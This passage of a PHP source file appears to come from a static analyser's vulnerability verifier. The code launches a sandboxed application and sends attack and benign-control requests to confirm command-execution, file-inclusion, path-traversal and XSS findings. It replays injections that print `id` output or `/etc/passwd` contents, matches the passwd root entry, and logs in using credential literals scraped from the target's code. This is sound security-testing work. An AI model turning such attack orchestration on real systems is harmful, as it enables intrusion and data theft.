<?php

declare(strict_types=1);

namespace Psalm\Internal\Online;

use Amp\Cancellation;
use Amp\CancelledException;
use Amp\CompositeCancellation;
use Amp\Socket\ConnectException;
use Amp\TimeoutCancellation;
use RuntimeException;
use Throwable;

use function Amp\Socket\connect;
use function Amp\delay;
use function abs;
use function array_filter;
use function array_keys;
use function array_map;
use function array_slice;
use function array_splice;
use function array_values;
use function base64_encode;
use function basename;
use function bin2hex;
use function chmod;
use function clearstatcache;
use function count;
use function dirname;
use function explode;
use function file_exists;
use function file_get_contents;
use function file_put_contents;
use function filesize;
use function hash;
use function http_build_query;
use function implode;
use function intdiv;
use function is_array;
use function is_dir;
use function is_int;
use function is_link;
use function is_string;
use function json_encode;
use function ltrim;
use function max;
use function microtime;
use function min;
use function mkdir;
use function preg_match;
use function preg_match_all;
use function preg_quote;
use function preg_replace;
use function preg_split;
use function random_bytes;
use function rawurlencode;
use function realpath;
use function rtrim;
use function str_contains;
use function str_ends_with;
use function str_replace;
use function str_starts_with;
use function strlen;
use function strpos;
use function strrev;
use function strrpos;
use function strtolower;
use function substr;
use function token_get_all;
use function trim;
use function unlink;

use const DIRECTORY_SEPARATOR;
use const JSON_THROW_ON_ERROR;
use const JSON_UNESCAPED_SLASHES;
use const PHP_QUERY_RFC3986;
use const PREG_SET_ORDER;
use const T_INLINE_HTML;
use const T_OPEN_TAG;
use const T_OPEN_TAG_WITH_ECHO;

/**
 * @internal
 * @psalm-type Attempt = array{
 *     attack: array<string, string>,
 *     replay: array<string, string>|null,
 *     control: array<string, string>
 * }
 * @psalm-type AttemptResult = array{
 *     Attempt,
 *     int,
 *     string,
 *     bool,
 *     bool,
 *     string|null,
 *     string,
 *     bool,
 *     bool,
 *     bool
 * }
 */
final class Verifier
{
    private const MAX_RAW_RESPONSE_BYTES = 8_000;
    private const MAX_ROUTE_PROBE_SECONDS = 8.0;
    private const MAX_ROUTE_REQUEST_SECONDS = 1.5;

    public function __construct(
        private readonly StackLauncher $stackLauncher,
        private readonly int $timeout,
        private readonly ?Cancellation $runCancellation = null,
    ) {
    }

    /**
     * @param array<string, mixed> $finding
     * @return array{
     *     exploited: bool,
     *     causal_effect_observed: bool,
     *     attack_sink_reached: bool,
     *     benign_control_passed: bool,
     *     control_sink_reached: bool,
     *     control_effect_observed: bool,
     *     method: 'GET'|'POST',
     *     endpoint: string,
     *     route_resolution: 'probe'|'repository-path',
     *     route_probe: array{
     *         reason: 'explicit-request-path'|'token-observed'|'stable-http-miss'|'deadline',
     *         elapsed_ms: int,
     *         attempts: int,
     *         statuses: array<string, int>
     *     },
     *     attack_parameters: array<string, string>,
     *     attack_attempts: int,
     *     control_parameters: array<string, string>,
     *     attack_response_sha256: string,
     *     control_response_sha256: string,
     *     http_status: int|null,
     *     reflection: array{parameters: array<string, string>, evidence: ?string, response_sha256: string}|null,
     *     authentication?: array{
     *         method: 'POST',
     *         path: string,
     *         credential_field: string,
     *         cookie_names: list<string>,
     *         source: 'same-entrypoint-literal'
     *     },
     *     proof: array{
     *         command: string,
     *         command_redacted: false,
     *         stdout: string,
     *         output_safety: 'oracle-proof'
     *     },
     *     nonce: string,
     *     stack: array<string, scalar|null>
     * }
     */
    public function verify(
        array $finding,
        string $root,
        string $proofDirectory,
        bool $allowDeclaredCompose = false,
    ): array {
        $input = $finding['input'] ?? null;
        $family = $finding['family'] ?? null;
        $file = $finding['file'] ?? null;
        if (!is_array($input) || !is_string($family) || !is_string($file)) {
            throw new RuntimeException('Finding does not contain a verifiable source, family, and file');
        }
        /** @var array<string, mixed> $input */

        RepositoryManager::makeDirectory($proofDirectory);
        if (!chmod($proofDirectory, 0777)) {
            throw new RuntimeException('Could not make the verification evidence directory container-writable');
        }
        $nonce = bin2hex(random_bytes(12));
        $canary = $proofDirectory . DIRECTORY_SEPARATOR . 'canary-' . $nonce;
        $controlCanary = $proofDirectory . DIRECTORY_SEPARATOR . 'control-' . $nonce;
        $sinkMarker = $proofDirectory . DIRECTORY_SEPARATOR . 'sink-' . $nonce . '.log';
        $callbackLog = $proofDirectory . DIRECTORY_SEPARATOR . 'callback-' . $nonce . '.log';
        $containerCanary = '/psalm-online-proof/' . basename($canary);
        $containerControlCanary = '/psalm-online-proof/' . basename($controlCanary);
        $containerSinkMarker = '/psalm-online-proof/' . basename($sinkMarker);
        $callableName = 'psalm_online_callable_' . $nonce;
        $instrumentation = self::instrumentSink(
            $finding,
            $root,
            $containerSinkMarker,
            $nonce,
            $callableName,
            $containerCanary,
        );
        $callbackRouter = $proofDirectory . DIRECTORY_SEPARATOR . 'callback-router-' . $nonce . '.php';
        $routerCode = '<?php file_put_contents('
            . self::phpString('/proof/' . basename($callbackLog))
            . ', (string) ($_SERVER["REQUEST_URI"] ?? "") . "\\n", FILE_APPEND); '
            . 'header("Content-Type: text/plain"); echo '
            . self::phpString($nonce)
            . ';';
        if (file_put_contents($callbackRouter, $routerCode) === false) {
            throw new RuntimeException('Could not create the verification controller');
        }
        $entrypoint = self::entrypoint($input, $file);
        $probe = $root . DIRECTORY_SEPARATOR . dirname($entrypoint) . DIRECTORY_SEPARATOR
            . 'psalm-online-probe-' . $nonce . '.php';
        try {
            self::writeProbe($root, $probe, $nonce);
            $stack = $this->stackLauncher->launch(
                $root,
                $proofDirectory,
                $callbackRouter,
                $finding,
                $allowDeclaredCompose,
            );
            try {
                $this->awaitServer($stack->port);
                $attempts = $this->payloads(
                    $finding,
                    $input,
                    $nonce,
                    $containerCanary,
                    $containerControlCanary,
                    $proofDirectory,
                    '/psalm-online-proof',
                    'http://psalm-online-callback:8080',
                    'http://localhost:' . (string) ($stack->metadata['container_port'] ?? 80) . '/',
                    $callableName,
                );
                [$method, $path, $routeResolution, $routeProbe] = $this->requestTarget(
                    $stack,
                    $entrypoint,
                    $probe,
                    $input,
                );
                $oracle = [
                    'sink' => $sinkMarker,
                    'canary' => $canary,
                    'control_canary' => $controlCanary,
                    'callback' => $callbackLog,
                    'nonce' => $nonce,
                ];
                $authentication = $this->authenticateSameEndpoint($stack->port, $path, $root, $entrypoint);
                if ($authentication !== null) {
                    $input['authenticated_cookies'] = $authentication['cookies'];
                    $input['authentication'] = [
                        'method' => 'POST',
                        'path' => $authentication['path'],
                        'credential_field' => $authentication['credential_field'],
                        'cookie_names' => array_keys($authentication['cookies']),
                        'source' => 'same-entrypoint-literal',
                    ];
                }
                $attemptResult = $this->executeAttempts(
                    $stack,
                    $method,
                    $path,
                    $attempts,
                    $input,
                    $family,
                    $oracle,
                    $root,
                );
                $verification = $this->verificationResult(
                    $finding,
                    $input,
                    $family,
                    $file,
                    $nonce,
                    $callbackLog,
                    $containerCanary,
                    $stack,
                    $method,
                    $path,
                    $routeResolution,
                    $routeProbe,
                    $attemptResult,
                );
            } finally {
                $stack->stop();
            }
        } finally {
            self::unlinkIfExists($probe);
            if (file_put_contents($instrumentation['file'], $instrumentation['code']) === false) {
                throw new RuntimeException('Could not restore the instrumented sink file');
            }
        }

        return $verification;
    }

    /**
     * @param array<string, mixed> $finding
     * @param array<string, mixed> $input
     * @param AttemptResult $result
     * @param 'GET'|'POST' $method
     * @param 'probe'|'repository-path' $routeResolution
     * @param array{
     *     reason: 'explicit-request-path'|'token-observed'|'stable-http-miss'|'deadline',
     *     elapsed_ms: int,
     *     attempts: int,
     *     statuses: array<string, int>
     * } $routeProbe
     * @return array{
     *     exploited: bool,
     *     causal_effect_observed: bool,
     *     attack_sink_reached: bool,
     *     benign_control_passed: bool,
     *     control_sink_reached: bool,
     *     control_effect_observed: bool,
     *     method: 'GET'|'POST',
     *     endpoint: string,
     *     route_resolution: 'probe'|'repository-path',
     *     route_probe: array{
     *         reason: 'explicit-request-path'|'token-observed'|'stable-http-miss'|'deadline',
     *         elapsed_ms: int,
     *         attempts: int,
     *         statuses: array<string, int>
     *     },
     *     attack_parameters: array<string, string>,
     *     attack_attempts: int,
     *     control_parameters: array<string, string>,
     *     attack_response_sha256: string,
     *     control_response_sha256: string,
     *     http_status: int|null,
     *     reflection: array{parameters: array<string, string>, evidence: ?string, response_sha256: string}|null,
     *     authentication?: array{
     *         method: 'POST',
     *         path: string,
     *         credential_field: string,
     *         cookie_names: list<string>,
     *         source: 'same-entrypoint-literal'
     *     },
     *     proof: array{command: string, command_redacted: false, stdout: string, output_safety: 'oracle-proof'},
     *     nonce: string,
     *     stack: array<string, scalar|null>
     * }
     */
    private function verificationResult(
        array $finding,
        array $input,
        string $family,
        string $file,
        string $nonce,
        string $callbackLog,
        string $containerCanary,
        RunningStack $stack,
        string $method,
        string $path,
        string $routeResolution,
        array $routeProbe,
        array $result,
    ): array {
        [
            $attempt,
            $attackIndex,
            $attackResponse,
            $attackSinkReached,
            $effectObserved,
            $effectDetail,
            $controlResponse,
            $controlSinkReached,
            $controlEffectObserved,
            $controlPassed,
        ] = $result;
        $attack = $attempt['attack'];
        $replay = $attempt['replay'];
        $reflection = $attackSinkReached && $effectObserved && $controlPassed && $replay !== null
            ? $this->reflect(
                $stack->port,
                $method,
                $path,
                $replay,
                $input,
                $family,
                $effectDetail,
                $controlResponse,
            )
            : null;
        $proofCommand = $family === 'cross-site-scripting'
            ? self::browserReproductionCommand($stack->port, $method, $path, $attack, $input)
            : self::reproductionCommand($stack->port, $method, $path, $attack, $input, $this->timeout);
        if ($reflection !== null && $reflection['evidence'] !== null) {
            $proofCommand = "# 1. Oracle: the injection leaves a nonce-bound artifact in the sandbox\n"
                . $proofCommand
                . "\n# 2. Reflection: the same injection, with its output in the HTTP response\n"
                . self::reproductionCommand(
                    $stack->port,
                    $method,
                    $path,
                    $reflection['parameters'],
                    $input,
                    $this->timeout,
                    false,
                );
        }
        $proofTranscript = self::proofTranscript(
            $family,
            $file,
            $finding['line'] ?? null,
            $attackResponse,
            $attackSinkReached,
            $effectObserved,
            $controlPassed,
            $controlEffectObserved,
            $effectDetail,
            self::evidencePath($family, $callbackLog, $containerCanary, $input),
            $reflection,
        );
        /**
         * @var array{
         *     method: 'POST',
         *     path: string,
         *     credential_field: string,
         *     cookie_names: list<string>,
         *     source: 'same-entrypoint-literal'
         * }|null $authentication
         */
        $authentication = is_array($input['authentication'] ?? null) ? $input['authentication'] : null;

        return [
            'exploited' => $attackSinkReached && $effectObserved && $controlPassed,
            'causal_effect_observed' => $effectObserved,
            'attack_sink_reached' => $attackSinkReached,
            'benign_control_passed' => $controlPassed,
            'control_sink_reached' => $controlSinkReached,
            'control_effect_observed' => $controlEffectObserved,
            'method' => $method,
            'endpoint' => $path,
            'route_resolution' => $routeResolution,
            'route_probe' => $routeProbe,
            'attack_parameters' => $attack,
            'attack_attempts' => $attackIndex + 1,
            'control_parameters' => $attempt['control'],
            'attack_response_sha256' => hash('sha256', $attackResponse),
            'control_response_sha256' => hash('sha256', $controlResponse),
            'http_status' => self::responseStatus($attackResponse),
            'reflection' => $reflection === null ? null : [
                'parameters' => $reflection['parameters'],
                'evidence' => $reflection['evidence'],
                'response_sha256' => hash('sha256', $reflection['response']),
            ],
            ...$authentication !== null
                ? ['authentication' => $authentication]
                : [],
            'proof' => [
                'command' => $proofCommand,
                'command_redacted' => false,
                'stdout' => $proofTranscript,
                'output_safety' => 'oracle-proof',
            ],
            'nonce' => $nonce,
            'stack' => $stack->metadata,
        ];
    }

    /**
     * @param non-empty-list<Attempt> $attempts
     * @param array<string, mixed> $input
     * @param array{sink: string, canary: string, control_canary: string, callback: string, nonce: string} $oracle
     * @return AttemptResult
     */
    private function executeAttempts(
        RunningStack $stack,
        string $method,
        string $path,
        array $attempts,
        array $input,
        string $family,
        array $oracle,
        string $root,
    ): array {
        if (self::isDifferentialFamily($family)) {
            [
                $attempt,
                $attackIndex,
                $attackResponse,
                $attackSinkReached,
                $effectObserved,
                $effectDetail,
                $controlResponse,
                $controlSinkReached,
            ] = $this->differentialAttack(
                $stack->port,
                $method,
                $path,
                $attempts,
                $input,
                $oracle['sink'],
                $oracle['canary'],
            );
            return [
                $attempt,
                $attackIndex,
                $attackResponse,
                $attackSinkReached,
                $effectObserved,
                $effectDetail,
                $controlResponse,
                $controlSinkReached,
                false,
                $controlSinkReached && $effectObserved,
            ];
        }
        if ($family === 'cross-site-scripting') {
            return $this->browserAttack(
                $stack,
                $method,
                $path,
                $attempts,
                $input,
                $oracle['sink'],
                $oracle['callback'],
                $oracle['nonce'],
                $root,
            );
        }

        [$attempt, $attackIndex, $attackResponse, $attackSinkReached, $effectObserved, $effectDetail]
            = $this->attack($stack->port, $method, $path, $attempts, $input, $family, $oracle);
        if ($family === 'path-traversal'
            && self::isDirectoryRead($input)
            && $effectObserved
            && $effectDetail !== null
            && file_put_contents($oracle['canary'] . '.listing-proof', $effectDetail . "\n") === false
        ) {
            throw new RuntimeException('Could not persist the directory listing oracle');
        }
        $attackMarkerSize = $attackSinkReached ? (int) filesize($oracle['sink']) : 0;
        [$controlResponse, $controlSinkReached, $controlEffectObserved, $controlPassed] = $this->verifyControl(
            $stack->port,
            $method,
            $path,
            $attempt['control'],
            $input,
            $family,
            $oracle['canary'],
            $oracle['control_canary'],
            $oracle['callback'],
            $oracle['nonce'],
            $oracle['sink'],
            $attackMarkerSize,
        );

        return [
            $attempt,
            $attackIndex,
            $attackResponse,
            $attackSinkReached,
            $effectObserved,
            $effectDetail,
            $controlResponse,
            $controlSinkReached,
            $controlEffectObserved,
            $controlPassed,
        ];
    }

    /**
     * Put a PHP file next to the entrypoint. It prints the token's SHA-256, which neither its source nor its URL
     * contains, so only PHP running the file produces it.
     */
    private static function writeProbe(string $root, string $probe, string $nonce): void
    {
        $rootPath = realpath($root);
        $directory = realpath(dirname($probe));
        if ($rootPath === false
            || $directory === false
            || ($directory !== $rootPath && !str_starts_with($directory, $rootPath . DIRECTORY_SEPARATOR))
        ) {
            throw new RuntimeException('Finding entrypoint escaped the repository checkout');
        }
        if (file_put_contents($probe, '<?php echo hash(\'sha256\', ' . self::phpString($nonce) . ");\n") === false
            || !chmod($probe, 0644)
        ) {
            throw new RuntimeException('Could not create the route probe');
        }
    }

    /**
     * Log in through a same-file session gate using a credential literal committed in the endpoint. The login is
     * sent to the application itself and only its resulting session cookie is reused; no session state is forged.
     *
     * @return array{path: string, credential_field: string, cookies: non-empty-array<string, string>}|null
     */
    private function authenticateSameEndpoint(int $port, string $path, string $root, string $entrypoint): ?array
    {
        $credential = self::sameEndpointCredential($root, $entrypoint);
        if ($credential === null) {
            return null;
        }
        $loginPath = explode('?', $path, 2)[0];
        $response = $this->request(
            $port,
            'POST',
            $loginPath,
            [$credential['field'] => $credential['value']],
            [],
        );
        $cookies = self::responseCookies($response);
        if ($cookies === []) {
            return null;
        }

        return [
            'path' => $loginPath,
            'credential_field' => $credential['field'],
            'cookies' => $cookies,
        ];
    }

    /** @return array{field: string, value: string}|null */
    private static function sameEndpointCredential(string $root, string $entrypoint): ?array
    {
        $rootPath = realpath($root);
        $file = realpath($root . DIRECTORY_SEPARATOR . $entrypoint);
        if ($rootPath === false
            || $file === false
            || !str_starts_with($file, $rootPath . DIRECTORY_SEPARATOR)
        ) {
            return null;
        }
        $code = file_get_contents($file);
        if (!is_string($code)
            || preg_match(
                '/(?:!\s*isset\s*\(\s*|empty\s*\(\s*)\$_SESSION\s*\[\s*([\'\"])[^\'\"]+\1\s*\]/',
                $code,
            ) !== 1
        ) {
            return null;
        }

        $requestField = '\$_(?:POST|REQUEST)\s*\[\s*([\'\"])([A-Za-z0-9_.-]+)\1\s*\]';
        if (preg_match(
            '/' . $requestField . '\s*={2,3}\s*([\'\"])([^\'\"\r\n]+)\3/',
            $code,
            $literal,
        ) === 1 && isset($literal[2], $literal[4])) {
            return ['field' => $literal[2], 'value' => $literal[4]];
        }
        if (preg_match('/' . $requestField . '\s*={2,3}\s*\$([A-Za-z_][A-Za-z0-9_]*)/', $code, $variable) !== 1
            || !isset($variable[2], $variable[3])
        ) {
            return null;
        }
        $assignment = '/\$' . preg_quote($variable[3], '/') . '\s*=\s*([\'\"])([^\'\"\r\n]+)\1\s*;/';
        if (preg_match($assignment, $code, $value) !== 1 || !isset($value[2])) {
            return null;
        }

        return ['field' => $variable[2], 'value' => $value[2]];
    }

    /**
     * @return array<string, string>
     * @psalm-pure
     */
    private static function responseCookies(string $response): array
    {
        preg_match_all(
            '/^Set-Cookie:\s*([A-Za-z0-9_.-]+)=([^;\r\n]*)/mi',
            $response,
            $matches,
            PREG_SET_ORDER,
        );
        $cookies = [];
        foreach ($matches as $match) {
            if (isset($match[1], $match[2]) && $match[2] !== '') {
                $cookies[$match[1]] = $match[2];
            }
        }
        return $cookies;
    }

    /**
     * @param array<string, mixed> $input
     * @psalm-pure
     */
    private static function entrypoint(array $input, string $file): string
    {
        return is_string($input['endpoint_file'] ?? null) && $input['endpoint_file'] !== ''
            ? $input['endpoint_file']
            : $file;
    }

    /**
     * @param array<string, mixed> $input
     * @return array{
     *     'GET'|'POST',
     *     string,
     *     'probe'|'repository-path',
     *     array{
     *         reason: 'explicit-request-path'|'token-observed'|'stable-http-miss'|'deadline',
     *         elapsed_ms: int,
     *         attempts: int,
     *         statuses: array<string, int>
     *     }
     * }
     */
    private function requestTarget(RunningStack $stack, string $entrypoint, string $probe, array $input): array
    {
        $method = ($input['method'] ?? $input['superglobal'] ?? 'GET') === 'POST' ? 'POST' : 'GET';
        if (is_string($input['request_path'] ?? null) && str_starts_with($input['request_path'], '/')) {
            $requestedPath = $input['request_path'];
            return [$method, $requestedPath, 'repository-path', [
                'reason' => 'explicit-request-path',
                'elapsed_ms' => 0,
                'attempts' => 0,
                'statuses' => [],
            ]];
        }
        $routeProbe = $this->servedPath($stack->port, $entrypoint, $probe);
        $path = $routeProbe['path'];
        $routeResolution = 'probe';
        if ($path === null) {
            $routeResolution = 'repository-path';
            $served = $entrypoint;
            if ($stack->documentRoot !== '' && str_starts_with($served, $stack->documentRoot . '/')) {
                $served = substr($served, strlen($stack->documentRoot) + 1);
            }
            $path = '/' . self::urlPath($served);
        }
        /** @var array<string, string> $query */
        $query = is_array($input['query_parameters'] ?? null) ? $input['query_parameters'] : [];
        if ($method === 'POST' && $query !== []) {
            $path .= '?' . http_build_query($query, '', '&', PHP_QUERY_RFC3986);
        }

        unset($routeProbe['path']);
        return [$method, $path, $routeResolution, $routeProbe];
    }

    /** @psalm-pure */
    private static function probeToken(string $nonce): string
    {
        return hash('sha256', $nonce);
    }

    /**
     * The URL path the stack serves the entrypoint at. A container often serves a subdirectory of the repository
     * (`COPY ./app/ /var/www/html`), so the probe next to the entrypoint is requested below each suffix of the
     * entrypoint's directory, longest first, until PHP answers with the token. The wait also covers applications
     * that accept connections before they serve requests.
     *
     * @return array{
     *     path: string|null,
     *     reason: 'token-observed'|'stable-http-miss'|'deadline',
     *     elapsed_ms: int,
     *     attempts: int,
     *     statuses: array<string, int>
     * }
     */
    private function servedPath(int $port, string $entrypoint, string $probe): array
    {
        $started = microtime(true);
        $token = self::probeToken(substr(basename($probe, '.php'), strlen('psalm-online-probe-')));
        $directories = array_values(array_filter(
            explode('/', dirname(str_replace('\\', '/', $entrypoint))),
            static fn(string $segment): bool => $segment !== '' && $segment !== '.',
        ));
        $prefixes = [];
        for ($i = 0; $i <= count($directories); $i++) {
            $prefix = implode('/', array_slice($directories, $i));
            $prefixes[] = $prefix === '' ? '/' : '/' . self::urlPath($prefix) . '/';
        }

        $deadline = $started + min(self::MAX_ROUTE_PROBE_SECONDS, max(1.0, (float) $this->timeout));
        $attempts = 0;
        $statuses = [];
        $previousMissStatuses = null;
        do {
            $retry = false;
            $passStatuses = [];
            foreach ($prefixes as $prefix) {
                $candidate = $prefix . rawurlencode(basename($probe));
                $remaining = $deadline - microtime(true);
                if ($remaining <= 0.0) {
                    break 2;
                }
                $attempts++;
                try {
                    $response = $this->request(
                        $port,
                        'GET',
                        $candidate,
                        [],
                        [],
                        min(self::MAX_ROUTE_REQUEST_SECONDS, $remaining),
                    );
                } catch (RunDeadlineReached|RunInterrupted $e) {
                    throw $e;
                } catch (Throwable) {
                    $retry = true;
                    continue;
                }
                $status = self::responseStatus($response);
                if ($status !== null) {
                    $statuses[$candidate] = $status;
                    $passStatuses[$candidate] = $status;
                    $retry = $retry || $status >= 500;
                }
                if ($status === 200
                    && str_contains($response, $token)
                ) {
                    return [
                        'path' => $prefix . self::urlPath(basename($entrypoint)),
                        'reason' => 'token-observed',
                        'elapsed_ms' => (int) ((microtime(true) - $started) * 1_000.0),
                        'attempts' => $attempts,
                        'statuses' => $statuses,
                    ];
                }
            }
            if (!$retry) {
                if ($previousMissStatuses === $passStatuses) {
                    return [
                        'path' => null,
                        'reason' => 'stable-http-miss',
                        'elapsed_ms' => (int) ((microtime(true) - $started) * 1_000.0),
                        'attempts' => $attempts,
                        'statuses' => $statuses,
                    ];
                }
                $previousMissStatuses = $passStatuses;
                $this->delayForRetry(0.25);
                continue;
            }
            $previousMissStatuses = null;
            $this->delayForRetry(0.5);
        } while (microtime(true) < $deadline);

        return [
            'path' => null,
            'reason' => 'deadline',
            'elapsed_ms' => (int) ((microtime(true) - $started) * 1_000.0),
            'attempts' => $attempts,
            'statuses' => $statuses,
        ];
    }

    /** @psalm-pure */
    private static function responseStatus(string $response): ?int
    {
        if (preg_match('/^HTTP\/1\.[01]\s+(\d{3})\b/', $response, $match) !== 1 || !isset($match[1])) {
            return null;
        }
        return (int) $match[1];
    }

    /**
     * Send the attacks in turn until one produces the family's effect, starting each from a clean marker, canary
     * and callback log. Without an effect, the result is the last attempt's. The second element is its index.
     *
     * @param non-empty-list<Attempt> $attempts
     * @param array<string, mixed> $input
     * @param array{sink: string, canary: string, control_canary: string, callback: string, nonce: string} $oracle
     * @return array{Attempt, int, string, bool, bool, ?string}
     */
    private function attack(
        int $port,
        string $method,
        string $path,
        array $attempts,
        array $input,
        string $family,
        array $oracle,
    ): array {
        foreach ($attempts as $index => $attempt) {
            self::unlinkIfExists($oracle['sink']);
            self::unlinkIfExists($oracle['callback']);
            $this->prepareOracle(
                $family,
                $input,
                $oracle['canary'],
                $oracle['control_canary'],
                $oracle['nonce'],
            );
            $response = $this->request($port, $method, $path, $attempt['attack'], $input);
            $sinkReached = $this->awaitFile($oracle['sink']);
            [$effectObserved, $effectDetail] = $this->observeEffect(
                $family,
                $oracle['canary'],
                $oracle['callback'],
                $oracle['nonce'],
                $input,
                $response,
            );
            if ($effectObserved && $sinkReached) {
                break;
            }
        }

        return [$attempt, $index, $response, $sinkReached, $effectObserved, $effectDetail];
    }

    /**
     * @param non-empty-list<Attempt> $attempts
     * @param array<string, mixed> $input
     * @return array{Attempt, int, string, bool, bool, ?string, string, bool}
     */
    private function differentialAttack(
        int $port,
        string $method,
        string $path,
        array $attempts,
        array $input,
        string $sinkMarker,
        string $canary,
    ): array {
        foreach ($attempts as $index => $attempt) {
            self::unlinkIfExists($sinkMarker);
            self::unlinkIfExists($canary);
            $attackResponse = $this->request($port, $method, $path, $attempt['attack'], $input);
            $attackSinkReached = $this->awaitFile($sinkMarker);
            $attackMarkerSize = $attackSinkReached ? (int) filesize($sinkMarker) : 0;
            $controlResponse = $this->request($port, $method, $path, $attempt['control'], $input);
            $controlSinkReached = $this->awaitGrowth($sinkMarker, $attackMarkerSize);
            clearstatcache(true, $sinkMarker);
            $controlMarkerSize = $controlSinkReached ? (int) filesize($sinkMarker) : $attackMarkerSize;
            $attackConfirmation = $this->request($port, $method, $path, $attempt['attack'], $input);
            $attackConfirmationReached = $this->awaitGrowth($sinkMarker, $controlMarkerSize);
            clearstatcache(true, $sinkMarker);
            $confirmationMarkerSize = $attackConfirmationReached
                ? (int) filesize($sinkMarker)
                : $controlMarkerSize;
            $controlConfirmation = $this->request($port, $method, $path, $attempt['control'], $input);
            $controlConfirmationReached = $this->awaitGrowth($sinkMarker, $confirmationMarkerSize);
            $effectDetail = $attackSinkReached
                && $controlSinkReached
                && $attackConfirmationReached
                && $controlConfirmationReached
                ? self::differentialEvidence(
                    $attackResponse,
                    $controlResponse,
                    $attackConfirmation,
                    $controlConfirmation,
                    $attempt['attack'],
                    $attempt['control'],
                )
                : null;
            $effectObserved = $effectDetail !== null;
            if ($effectObserved) {
                if (file_put_contents($canary, $effectDetail) === false) {
                    throw new RuntimeException('Could not persist the differential oracle');
                }
                break;
            }
        }

        return [
            $attempt,
            $index,
            $attackResponse,
            $attackSinkReached,
            $effectObserved,
            $effectDetail,
            $controlResponse,
            $controlSinkReached,
        ];
    }

    /**
     * @param array<string, string> $attack
     * @param array<string, string> $control
     * @psalm-pure
     */
    private static function differentialEvidence(
        string $attackResponse,
        string $controlResponse,
        string $attackConfirmation,
        string $controlConfirmation,
        array $attack,
        array $control,
    ): ?string {
        $attackNormalized = self::normalizedDifferentialResponse($attackResponse, $attack, $control);
        $controlNormalized = self::normalizedDifferentialResponse($controlResponse, $attack, $control);
        $attackConfirmed = self::normalizedDifferentialResponse($attackConfirmation, $attack, $control);
        $controlConfirmed = self::normalizedDifferentialResponse($controlConfirmation, $attack, $control);
        if ($attackNormalized === null
            || $controlNormalized === null
            || $attackNormalized !== $attackConfirmed
            || $controlNormalized !== $controlConfirmed
            || $attackNormalized === $controlNormalized
        ) {
            return null;
        }

        return 'attack response ' . hash('sha256', $attackNormalized)
            . ' differs from negative control ' . hash('sha256', $controlNormalized);
    }

    /**
     * @param array<string, string> $attack
     * @param array<string, string> $control
     * @psalm-pure
     */
    private static function normalizedDifferentialResponse(
        string $response,
        array $attack,
        array $control,
    ): ?string {
        if (preg_match('/^HTTP\/1\.[01]\s+(\d{3})\b/', $response, $status) !== 1
            || !isset($status[1])
            || (int) $status[1] >= 500
        ) {
            return null;
        }
        $parts = explode("\r\n\r\n", $response, 2);
        $body = $parts[1] ?? '';
        if (trim($body) === '') {
            return null;
        }
        foreach ([$attack, $control] as $parameters) {
            foreach ($parameters as $key => $value) {
                $body = str_replace(
                    [$key, rawurlencode($key), $value, rawurlencode($value)],
                    ['[input-key]', '[input-key]', '[input-value]', '[input-value]'],
                    $body,
                );
            }
        }
        $body = preg_replace('/\s+/', ' ', trim($body));
        if (!is_string($body) || $body === '') {
            return null;
        }

        return $status[1] . "\n" . $body;
    }

    /**
     * @param non-empty-list<Attempt> $attempts
     * @param array<string, mixed> $input
     * @return array{Attempt, int, string, bool, bool, ?string, string, bool, bool, bool}
     */
    private function browserAttack(
        RunningStack $stack,
        string $method,
        string $path,
        array $attempts,
        array $input,
        string $sinkMarker,
        string $callbackLog,
        string $nonce,
        string $root,
    ): array {
        foreach ($attempts as $index => $attempt) {
            self::unlinkIfExists($sinkMarker);
            self::unlinkIfExists($callbackLog);
            $this->stackLauncher->runBrowser(
                $stack,
                $method,
                $path,
                $attempt['attack'],
                $input,
                dirname($callbackLog),
                $root,
            );
            $attackSinkReached = $this->awaitFile($sinkMarker);
            $effectPath = '/xss-' . $nonce . '-' . $index;
            $effectObserved = $this->awaitContent($callbackLog, $effectPath);
            $effectDetail = $effectObserved ? $effectPath : null;
            if ($attackSinkReached && $effectObserved) {
                break;
            }
        }
        $attackResponse = $this->request($stack->port, $method, $path, $attempt['attack'], $input);
        clearstatcache(true, $sinkMarker);
        $attackMarkerSize = file_exists($sinkMarker) ? (int) filesize($sinkMarker) : 0;
        self::unlinkIfExists($callbackLog);
        $this->stackLauncher->runBrowser(
            $stack,
            $method,
            $path,
            $attempt['control'],
            $input,
            dirname($callbackLog),
            $root,
        );
        $controlSinkReached = $this->awaitGrowth($sinkMarker, $attackMarkerSize);
        $controlEffectObserved = $this->awaitContent($callbackLog, $effectPath);
        $controlResponse = $this->request($stack->port, $method, $path, $attempt['control'], $input);
        $controlPassed = $controlSinkReached && !$controlEffectObserved;

        return [
            $attempt,
            $index,
            $attackResponse,
            $attackSinkReached,
            $effectObserved,
            $effectDetail,
            $controlResponse,
            $controlSinkReached,
            $controlEffectObserved,
            $controlPassed,
        ];
    }

    /**
     * Send the winning injection again in a form that prints its effect instead of writing the artifact: `id` to
     * standard output, or the include of `/etc/passwd`. The evidence counts only if the control response lacks it.
     *
     * @param array<string, string> $replay
     * @param array<string, mixed> $input
     * @return array{parameters: array<string, string>, evidence: ?string, response: string}
     */
    private function reflect(
        int $port,
        string $method,
        string $path,
        array $replay,
        array $input,
        string $family,
        ?string $effectDetail,
        string $controlResponse,
    ): array {
        $response = $this->request($port, $method, $path, $replay, $input);
        $evidence = self::reflectedEvidence($family, $response, $effectDetail);
        if ($evidence !== null && str_contains($controlResponse, $evidence)) {
            $evidence = null;
        }

        return ['parameters' => $replay, 'evidence' => $evidence, 'response' => $response];
    }

    /** @psalm-pure */
    private static function reflectedEvidence(string $family, string $response, ?string $effectDetail): ?string
    {
        if ($family === 'os-command-execution') {
            return $effectDetail !== null && str_contains($response, $effectDetail) ? $effectDetail : null;
        }
        if (($family === 'local-file-inclusion' || $family === 'path-traversal')
            // The page may print markup before the included file on the same line.
            && preg_match('/root:[^:\r\n]*:0:0:[^:\r\n]*:[^:\r\n]*:[^:\r\n<]*/', $response, $matches) === 1
            && isset($matches[0])
        ) {
            return $matches[0];
        }

        return null;
    }

    /**
     * @param array<string, string> $control
     * @param array<string, mixed> $input
     * @return array{string, bool, bool, bool}
     */
    private function verifyControl(
        int $port,
        string $method,
        string $path,
        array $control,
        array $input,
        string $family,
        string $canary,
        string $controlCanary,
        string $callbackLog,
        string $nonce,
        string $sinkMarker,
        int $attackMarkerSize,
    ): array {
        // The attack oracle must not survive into the control branch. Removing it lets the
        // verifier prove that the benign request reaches the same sink without independently
        // producing the attack effect.
        self::unlinkIfExists($callbackLog);
        $this->prepareControlOracle($family, $input, $canary, $controlCanary, $nonce);
        $response = $this->request($port, $method, $path, $control, $input);
        $sinkReached = $this->awaitGrowth($sinkMarker, $attackMarkerSize);
